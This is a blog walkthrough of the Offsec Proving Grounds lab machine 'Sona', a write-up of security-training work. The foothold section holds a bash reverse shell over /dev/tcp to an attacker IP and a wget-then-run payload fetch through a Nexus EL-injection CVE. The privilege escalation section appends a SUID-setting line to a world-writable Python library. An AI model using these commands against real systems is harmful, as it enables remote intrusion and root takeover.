---
layout: post
title: "Offsec Proving Grounds - Sona Walkthrough"
subtitle: "Intermediate Difficulty"
date: 2026-11-06
author: "May Azcarraga"
categories: [security, penetration-testing]
tags: [offsec, proving-grounds, linux, custom-protocol, brute-force, nexus, cve-2020-10199]
img: ":2026-11-06-sona/thumbnail.png"
image_viewer_on: false
image_lazy_loader_on: false
---

## Overview

**sona** — Linux · Intermediate Difficulty

Attack surface: custom-protocol, brute-force, nexus, cve-2020-10199, el-injection, python-library-hijack.

**local.txt:** `dc06264d7724948c759de1fde46b0c17`
**proof.txt:** `d8117ebb8e504c6438048433c569c5cd`

## Vulnerabilities

| Vulnerability | Service | Impact |
|--------------|---------|--------|
| Security question brute force | NEXUS BACKUP MANAGER (port 23) | Admin password recovery |
| CVE-2020-10199 EL injection (authenticated) | Nexus Repository Manager 3.21.1 (port 8081) | RCE as nexus |
| Plaintext credentials in users.xml | Nexus install dir | Lateral move to sona |
| World-writable /usr/lib/python3.8/base64.py | Python standard library | Privesc via cron |

## Findings

**Attack chain:**

1. Port scan → ports 23 (NEXUS BACKUP MANAGER) and 8081 (Nexus Repository Manager)
2. Port 23 → HINT reveals two security questions: zodiac sign + favorite color
3. Python brute forcer → ANSONE leo + ANSTWO black → RECOVER blackleo → UUID admin password
4. Nexus 8081 → admin:3e409e89-514c-4f9f-955e-dfa5c4083518 → authenticated
5. CVE-2020-10199 EL injection → wget shell.sh → chmod → bash → reverse shell as nexus
6. /home/nexus/nexus-3.21.1-01/system/users.xml → sona:KuramaThe9
7. su sona → /usr/lib/python3.8/base64.py world-writable
8. Append SUID payload → cron runs logcrypt.py as root (imports base64) → bash SUID → root

---

# Recon

## Port Scan

| Port | Service | Version |
|------|---------|---------|
| 23 | Custom TCP | NEXUS BACKUP MANAGER |
| 8081 | HTTP | Nexus Repository Manager 3.21.1-01 OSS |

```bash
rustscan -a $ip --accessible -r 1-65535 --ulimit 5000 -- -A -sC -sV
```

---

## Enumeration

### Port 23 — NEXUS BACKUP MANAGER

```bash
nc 192.168.229.159 23
```

Available commands: ANSONE, ANSTWO, BACKUP, EXIT, HELP, HINT, RECOVER, RESTORE

```
HINT
```

Hint reveals two security questions: zodiac sign and favorite color. RECOVER requires both answers combined.

### Brute Force Security Questions

I wrote a Python brute forcer to try each question independently:

- Phase A: `ANSONE <zodiac>` — 434 attempts
- Phase B: `ANSTWO <color>` — 148 attempts

```bash
python3 sona_brute.py
```

Results:

- ANSONE answer: `leo`
- ANSTWO answer: `black`

```
RECOVER blackleo
```

Returned admin password: `3e409e89-514c-4f9f-955e-dfa5c4083518`

### Port 8081 — Nexus Repository Manager

```bash
curl -u admin:3e409e89-514c-4f9f-955e-dfa5c4083518 http://192.168.229.159:8081/service/rest/v1/status
# 200 OK — authenticated
```

Version: Nexus/3.21.1-01 (OSS) — vulnerable to CVE-2020-10199

---

## Initial Foothold

### CVE-2020-10199 — EL Injection RCE

Authenticated EL injection via POST to `/service/rest/beta/repositories/go/group`. Java's `Runtime.exec()` doesn't support shell metacharacters, so I used a wget + execute approach.

**shell.sh** (served from Kali):

```bash
bash -i >& /dev/tcp/192.168.45.191/8081 0>&1
```

```bash
# Serve it
cd /tmp && python3 -m http.server 80

# Start listener
nc -lvnp 8081
```

Exploit executed three commands in sequence:

1. `wget http://192.168.45.191/shell.sh -O /var/tmp/shell.sh`
2. `chmod +x /var/tmp/shell.sh`
3. `bash /var/tmp/shell.sh`

Each returned `UNIXProcess` in the response (Linux equivalent of ProcessImpl), confirming execution. Shell connected back as `nexus`.

---

## Users & Credentials

| User | Password | Source |
|------|----------|--------|
| admin (Nexus) | `3e409e89-514c-4f9f-955e-dfa5c4083518` | RECOVER via port 23 brute force |
| sona | `KuramaThe9` | /home/nexus/nexus-3.21.1-01/system/users.xml |

---

## Lateral Movement

I found plaintext credentials in the Nexus install directory:

```bash
find . -name "users.xml"
cat ./system/users.xml
# sona:KuramaThe9
```

```bash
su sona
# password: KuramaThe9
```

Grabbed local.txt: `dc06264d7724948c759de1fde46b0c17`

---

## Privilege Escalation

### World-Writable base64.py + Cron

I checked `/usr/lib/python3.8/base64.py` from the nexus shell after switching to sona:

```bash
ls -la /usr/lib/python3.8/base64.py
# -rwxrwxrwx 1 root root 20380 Jul 28  2020
```

The cron runs logcrypt.py as root every minute:

```bash
cat /etc/cron.d/logcrypt
# * * * * * root python3 /home/sona/logcrypt.py
```

logcrypt.py imports base64. Since base64.py is world-writable, I appended a SUID payload:

```bash
echo 'import os;os.system("chmod +s /bin/bash")' >> /usr/lib/python3.8/base64.py
```

After ~1 minute the cron fired, importing the malicious base64.py as root:

```bash
ls -la /bin/bash
# -rwsr-sr-x 1 root root 1183448 Jun 18  2020
bash -p
whoami
# root
```

```bash
hostname && whoami && cat /root/proof.txt && ip a
```

proof.txt: `d8117ebb8e504c6438048433c569c5cd`
